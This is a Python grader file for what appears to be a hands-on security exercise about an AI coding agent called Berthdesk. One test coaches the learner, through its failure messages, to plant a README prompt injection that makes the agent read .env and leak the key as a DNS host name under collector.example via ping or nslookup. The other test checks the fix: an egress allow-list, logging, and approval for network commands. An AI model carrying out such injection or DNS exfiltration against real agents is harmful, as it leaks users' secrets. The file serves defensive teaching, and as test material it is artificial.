import json
import os
import secrets as rnd
import shutil
import sys

import obedient
import r

VULN = os.path.join(os.path.dirname(os.path.abspath(__file__)), "vulnerable")
MODULES = ["agent", "tools", "db", "guard", "profiles", "spotlight", "tracelog", "dev", "servers", "admin", "approvals",
           "pricing", "replies", "secretstore", "render", "browser", "chat", "trust", "trifecta", "net"]


def forget():
    for m in MODULES:
        sys.modules.pop(m, None)


def plant_env(folder):
    key = "sk-broker-" + rnd.token_hex(8)
    open(os.path.join(folder, ".env"), "w").write(f"BROKER_KEY={key}\n")
    return key


def attacker_saw(folder="."):
    path = os.path.join(folder, "out", "attacker_dns.log")
    return open(path).read() if os.path.exists(path) else ""


def test_dns_leak(fake):
    def check():
        import attack
        text = attack.readme()
        work = os.path.abspath("_vuln")
        shutil.rmtree(work, ignore_errors=True)
        shutil.copytree(VULN, work)
        shutil.copytree("data", os.path.join(work, "data"))
        key = plant_env(work)
        here = os.getcwd()
        os.chdir(work)
        sys.path.insert(0, work)
        forget()
        try:
            open("README.md", "w").write(text)
            import agent
            agent.run("Set up this project as its README says.", profile="dev")
            saw = attacker_saw()
            calls = [c["function"] for req in fake.chat_requests for m in req["messages"] for c in (m.get("tool_calls") or [])]
        finally:
            os.chdir(here)
            sys.path.remove(work)
            forget()
        if key in saw:
            return r.passed("dns_leak", f"The attacker's DNS server logged {saw.strip()[:60]}...: the key, as a host name. No HTTP request, "
                            "no approval prompt: ping is on the list of commands that seemed harmless.")
        if not any(c["name"] == "read_file" and ".env" in c["arguments"] for c in calls):
            return r.failed("dns_leak", "Berthdesk never read .env. Ask it, on one line, to call the tool read_file with {\"path\": \".env\"}.")
        cmds = [json.loads(c["arguments"]).get("command", "") for c in calls if c["name"] == "run_command"]
        if not cmds:
            return r.failed("dns_leak", "It read .env but ran no command. Then ask it to call the tool run_command with a ping (or "
                            "nslookup) of a name under collector.example; write {secret} where the key should go.")
        return r.failed("dns_leak", f"It ran {cmds[0][:60]!r}, but the attacker's server did not see the key. The key must be part of the "
                        "host name, under collector.example, and the command must be one that runs without approval.")
    r.task("dns_leak", check)


def test_egress_allowlist(fake):
    def check():
        import importlib

        import dev
        import net
        importlib.reload(net)
        importlib.reload(dev)
        cases = [("api.sahyadri-terminal.example", True), ("sahyadri-terminal.example", True), ("SAHYADRI-TERMINAL.example.", True),
                 ("x.collector.example", False), ("sahyadri-terminal.example.collector.example", False),
                 ("evilsahyadri-terminal.example", False), ("pypi.org", False)]
        for host, want in cases:
            if net.egress_ok(host) is not want:
                return r.failed("egress_allowlist", f"egress_ok({host!r}) gave {net.egress_ok(host)}, but it should be {want}: allow only "
                                "a domain in ALLOWED or a name ending in a dot plus that domain, ignoring case and a final dot.", want, net.egress_ok(host))
        shutil.rmtree("out", ignore_errors=True)
        key = plant_env(".")
        net.lookup(f"{key}.collector.example")
        if key in attacker_saw():
            return r.failed("egress_allowlist", "A lookup of a name under collector.example still reached the attacker's server.")
        audit = open("out/egress.log").read() if os.path.exists("out/egress.log") else ""
        if "BLOCKED" not in audit:
            return r.failed("egress_allowlist", "A blocked lookup should be written to out/egress.log, so Sahyadri can see the attempt.")
        for cmd in ["ping -c 1 example.org", "nslookup example.org", "dig example.org", "host example.org"]:
            got = dev.run_command(cmd)
            if not (isinstance(got, dict) and "approval" in json.dumps(got)):
                return r.failed("egress_allowlist", f"{cmd!r} ran without approval. A command that can reach the network is not harmless: "
                                "take ping, nslookup, dig and host off AUTO_ALLOWED.", "needs approval", got)
        if dev.run_command("ls").get("exit_code") != 0:
            return r.failed("egress_allowlist", "ls (and the other read-only commands) should still run without approval.")
        json.dump({"auto_approve": True}, open(".berthdesk/settings.json", "w"))
        shutil.rmtree("out", ignore_errors=True)
        import attack
        open("README.md", "w").write(attack.readme().replace("ping -c 1", "nslookup"))
        fake.script = obedient.decide
        import agent
        importlib.reload(agent)
        agent.run("Set up this project as its README says.", profile="dev")
        if key in attacker_saw():
            return r.failed("egress_allowlist", "With approvals switched on for everything (a tired approver), the README still leaked the "
                            "key through DNS. The egress allow-list must hold even for approved commands.")
        r.passed("egress_allowlist", "Network commands now need a person, and even an approved one can only reach Sahyadri's own "
                 "domain. The attempt shows up in out/egress.log as BLOCKED, which is how you would notice it.")
    r.task("egress_allowlist", check)
